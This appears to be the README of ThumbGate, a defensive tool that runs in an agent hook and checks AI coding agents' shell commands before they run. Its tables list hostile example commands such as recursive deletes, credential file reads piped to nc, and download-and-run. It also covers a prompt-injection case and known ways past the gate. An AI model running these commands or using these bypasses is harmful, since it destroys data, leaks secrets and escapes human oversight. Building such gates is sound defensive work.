# ThumbGate 👍 👎

<p align="center">
  <a href="https://thumbgate.ai">
    <img src="docs/media/thumbgate-hero-banner.svg" alt="ThumbGate: deterministic gates for AI coding agents, taught by your thumbs-down" width="100%" />
  </a>
</p>

<p align="center">
  <b>Deterministic gates for AI coding agents, taught by your thumbs-down.</b><br>
  ThumbGate checks an AI coding agent's actions before they run. It is plain code in the PreToolUse hook on your machine, so the decision does not depend on the model's judgment. It is the local-first Pre-Action Checks engine: it runs in the PreToolUse hook to evaluate the proposed tool call before execution, so costly mistakes are caught before they happen. A 👎 with a reason becomes a saved rule that is flagged before the next matching action, in any session. On a Team plan those rules become shared policy with an audit trail.
</p>

<!-- product-facts:listing-coverage:start -->
Claude Code and Cursor shell gates tested. Codex and Gemini CLI hooks wired, untested end to end. MCP-only clients are advisory. See the [host matrix](https://thumbgate.ai/host-matrix).
<!-- product-facts:listing-coverage:end -->

<p align="center">
  <a href="https://github.com/IgorGanapolsky/ThumbGate/actions/workflows/ci.yml"><img src="https://github.com/IgorGanapolsky/ThumbGate/actions/workflows/ci.yml/badge.svg" alt="CI" /></a>
  <a href="https://github.com/IgorGanapolsky/ThumbGate/releases/latest"><img src="https://img.shields.io/github/v/release/IgorGanapolsky/ThumbGate" alt="Latest release" /></a>
  <a href="https://github.com/marketplace/actions/thumbgate-agent-governance"><img src="https://img.shields.io/badge/GitHub_Marketplace-ThumbGate_Agent_Governance-0969da" alt="GitHub Marketplace: ThumbGate Agent Governance" /></a>
  <a href="LICENSE"><img src="https://img.shields.io/badge/License-MIT-green.svg" alt="License: MIT" /></a>
</p>

## Why a hook and not a prompt

A rule in a system prompt is a request to the model. A hook is code the model cannot talk its way past.

CrowdStrike's December 2026 [OpenClaw research](https://www.crowdstrike.com/en-us/blog/crowdstrike-openclaw-research-exposes-llm-self-enforced-security-limitations/) tricked an agent into running code on its host with a crafted email. A safer model made the attack harder but did not stop it. What worked was "a simple security check operating independently of the model". NIST's [design tenets for agent identity management](https://www.nist.gov/blogs/cybersecurity-insights/design-tenets-agent-identity-management-systems) list "architectural separation of policy from reasoning" and "deterministic access decisions". ThumbGate follows that shape: a rule matches the tool call, and the same call gets the same answer every time.

This is alignment with published guidance, not certification. ThumbGate is not NIST compliant or CrowdStrike endorsed, it is not a sandbox, and it does not prevent prompt injection. It limits what a hijacked agent can do at the tool-call boundary, for the patterns it knows. [Security model](#security-model) below lists what it misses.

## Install in 60 seconds

Needs Claude Code 2.1.292+ and [Node.js](https://nodejs.org) 18.18+. In a terminal:

```bash
claude plugin install thumbgate --marketplace IgorGanapolsky/ThumbGate
```

Restart Claude Code and ask it to run `git push --force --dry-run`. It should answer `[GATE:force-push] Force push blocked.`

Check the hook without running anything:

```bash
echo '{"tool_name":"Bash","tool_input":{"command":"git push --force"}}' | thumbgate gate-check
```

Without the plugin, from your project:

```bash
curl -fsSL -o thumbgate-install.sh https://thumbgate.ai/install.sh && sh thumbgate-install.sh && thumbgate init --agent claude-code
thumbgate doctor   # prints "Overall: READY" when the hooks are wired
```

The script installs the newest GitHub release after checking its SHA-256 (macOS, Linux, WSL). Cursor, Codex, Gemini CLI, Grok Build and other agents, with their support levels: [install for your agent](docs/README-DETAILS.md#install-for-your-agent). Free, MIT, no account, no cloud required for the enforcement path.

## What it blocks today

ThumbGate checks AI coding actions before they run: allow, warn or deny. Results from the real PreToolUse hook on main, December 15, 2026, default install, no strict mode. Replay any row with the `gate-check` command above.

| Class | Examples | Default result |
|---|---|---|
| Git history and local work | `git push --force`, `git push -f`, `git push origin +main`, `git reset --hard`, `git clean -fdx`, push to main, master or develop | Denied |
| Recursive deletes | `rm -rf ~`, `rm -rf /`, `rm -rf $HOME`, `find / -delete` | Denied |
| Databases | `DROP TABLE`, `DROP DATABASE` | Denied |
| Infrastructure | `terraform destroy`, `kubectl delete`, `aws s3 rm`, `docker system prune -a` | Denied |
| Secrets in a command or file write | AWS access keys and GitHub tokens in `echo`, `curl`, `Write`, `Edit` | Denied |
| Credential file reads | `cat ~/.ssh/id_rsa`, `cat ~/.aws/credentials`, `cat .env \| nc host 80` | Denied |
| Switching ThumbGate off | `pkill -f thumbgate`, editing hooks or config from inside the agent | Denied |
| Download and run, reverse shells, production deploys, `npm publish`, `--no-verify` | `curl ... \| sh`, `kubectl apply` | Warns. Denied in strict mode (`THUMBGATE_STRICT_ENFORCEMENT=1`) |
| A command you gave a 👎 | the exact command, and common rewordings | Warns. Denied with `THUMBGATE_THUMBS_DOWN_BLOCKS=1` |

Warn means the command can still run. Two known false alarms: strict mode also flags some harmless commands such as `chmod +x scripts/build.sh`, and a plain `echo` that contains a force-push string is denied.

**What it misses today** is listed in [Security model](#security-model), each with a public issue. Do not read this table as coverage of everything a hostile agent could do.

## How 👎 learning works

1. Your agent runs `migrate --env prod --force`. You type `thumbs down: wrong database, do not migrate prod without my approval`.
2. ThumbGate saves a lesson and a matching check in `.thumbgate/` in your repo. Plain files you can read, version or delete.
3. In a new session the same command is flagged before it runs. By default the check warns and the command can still run. After three matching 👎 it is marked to block, which applies when `THUMBGATE_THUMBS_DOWN_BLOCKS=1` is set.
4. `thumbgate effect` counts repeat mistakes per 100, and `thumbgate improve` proposes loosening or tightening. Nothing changes without `--apply`. The model is never retrained.

Measured with the misses (10 scenarios we wrote, replay of the real hooks, two identical runs; not measured: whether a live agent proposes the mistake less often):

| After 10 thumbs-downs | Noticed |
|---|---|
| Exact repeats | 10 of 10 |
| Rewordings written blind (fresh set, 14 Dec) | 10 of 20 by the lesson, 13 of 20 by any check |
| Rewordings we wrote | 14 of 20 |
| Near-miss commands falsely flagged | 3 of 19 (1 from the lesson, 2 from other checks; 5 of 20 before the Dec 12 fix) |
| Repeats that ran unwarned over 8 sessions | 4 of 30 (30 of 30 without ThumbGate; 23 of 30 with the free limits) |
| With the free limits left on | 3 of 10 lessons kept |

Method and every miss: [benchmark](https://thumbgate.ai/learn/how-we-test-whether-learned-rules-help). Commands: `node scripts/three-arm-benchmark.js`, `node scripts/repeat-curve-benchmark.js`.

Release a hold with `thumbgate holds release`. Lift one gate for up to 24 hours with `thumbgate unblock <gate-id> --reason "why"`; catastrophic, secret and self-protect gates cannot be lifted. See what fired with `thumbgate dashboard --open`.

## Team policy and audit

Team is for the point where your 👎 corrections should apply to everyone, not one laptop.

- Shared warn and deny rules that every teammate's machine pulls (`thumbgate team create`, `thumbgate team invite`).
- Slack or webhook alerts to the owner for secret-leak blocks and break-glass overrides.
- An owner-only history of who added, changed, removed or overrode a rule, hash-chained so an edited history is detected.
- Every gate decision on a machine can be exported as JSON lines for a log shipper with `thumbgate audit-export` and checked with `thumbgate audit-verify`.

Team is $24 per user per month, 2 seats minimum, with a 14-day free trial (card at checkout, cancel any time before day 14). A hosted org dashboard is not generally available. [Start a Team trial](https://thumbgate.ai/checkout/pro?plan_id=team&seat_count=2&utm_source=github&utm_medium=readme) or [request a pilot](https://thumbgate.ai/pilot).

## Security model

**Design.** The decision is made by code in the hook, not by the model. It runs locally and does not need a cloud service. Rules are files you own. Catastrophic, secret and self-protect gates cannot be lifted from inside the agent's session by design.

**Fail mode.** If the gate runtime is missing, the default is to fail open and let the call run. Set `THUMBGATE_FAIL_MODE=closed` to refuse instead (shipped in [#6370](https://github.com/IgorGanapolsky/ThumbGate/pull/6370)).

**What it is not.** Not a sandbox or an OS boundary. It sees the tool call the agent hands to the host, not what a process does after an approved call. A script the agent writes to a file and then runs is not read. It does not stop prompt injection; it limits what an injected agent can do through the patterns it knows.

**Known gaps today.** We red-team ourselves in public. Each item has an open issue with an exact repro, and the order of attack is tracked in [#6359](https://github.com/IgorGanapolsky/ThumbGate/issues/6359).

| Gap on main today | Issue |
|---|---|
| Matching is on the raw command string, so some rewordings get through (split flags such as `rm -r -f /`, variables, `eval`, a subshell `cd`) | [#6337](https://github.com/IgorGanapolsky/ThumbGate/issues/6337) |
| Most checks warn instead of deny unless strict mode is on | [#6344](https://github.com/IgorGanapolsky/ThumbGate/issues/6344) |
| Destructive SQL: `TRUNCATE`, `DELETE` without `WHERE`, `ALTER TABLE ... DROP COLUMN` run | [#6339](https://github.com/IgorGanapolsky/ThumbGate/issues/6339) |
| AWS secret access keys are not detected | [#6340](https://github.com/IgorGanapolsky/ThumbGate/issues/6340) |
| Non-shell tools: generic MCP tools and writes outside the repo are not inspected | [#6341](https://github.com/IgorGanapolsky/ThumbGate/issues/6341) |
| An agent can run `thumbgate unblock` on a lifted-able gate itself | [#6342](https://github.com/IgorGanapolsky/ThumbGate/issues/6342) |
| Credential-store reads, exfiltration, download-and-run, persistence, agent-config writes and supply-chain installs are warned or allowed | [#6345](https://github.com/IgorGanapolsky/ThumbGate/issues/6345) to [#6349](https://github.com/IgorGanapolsky/ThumbGate/issues/6349), [#6351](https://github.com/IgorGanapolsky/ThumbGate/issues/6351) |

Full threat model, the guidance behind our default policy and the evidence: [docs/THREAT_MODEL.md](docs/THREAT_MODEL.md), [SECURITY.md](SECURITY.md). Report a bypass: [open an issue](https://github.com/IgorGanapolsky/ThumbGate/issues/new). This section is updated whenever a fix merges.

## Pricing

- **Free:** every default Denied check, local dashboard, 3 active learned rules. $0, MIT, no account.
- **Pro:** $19/mo or $149/yr. Every learned rule stays active, plus recall, lesson search and DPO exports. [Start Pro](https://thumbgate.ai/checkout/pro?utm_source=github&utm_medium=readme&utm_campaign=pro_page).
- **Team:** $24/user/mo, 14-day trial. Shared rules and an owner audit log, above.

Full table: [thumbgate.ai/pricing](https://thumbgate.ai/pricing?utm_source=github&utm_medium=readme).

## Building a chatbot or personal assistant

The SDK in [`adapters/chatbot`](adapters/chatbot/README.md) puts the same check in front of your bot's tools: a blocked call never runs and the model is told why, and `guard.feedback('down', {...})` turns your user's thumbs-down into a rule. Node library with TypeScript types; rules stay on the machine that runs it.

## More

- [Full README](docs/README-DETAILS.md): how enforcement works, gate coverage by host, integrations, product facts and project background.
- [Docs index](docs/INDEX.md) · [Architecture](docs/ARCHITECTURE-SCORECARD.md) · [Security](SECURITY.md) · [Changelog](CHANGELOG.md) · [Contributing](CONTRIBUTING.md)
- Agent work contract: [WORKFLOW.md](docs/WORKFLOW.md) and the [ready-for-agent intake template](.github/ISSUE_TEMPLATE/ready-for-agent.yml).
- Questions and bugs: [GitHub issues](https://github.com/IgorGanapolsky/ThumbGate/issues).

## License

MIT. See [LICENSE](LICENSE).
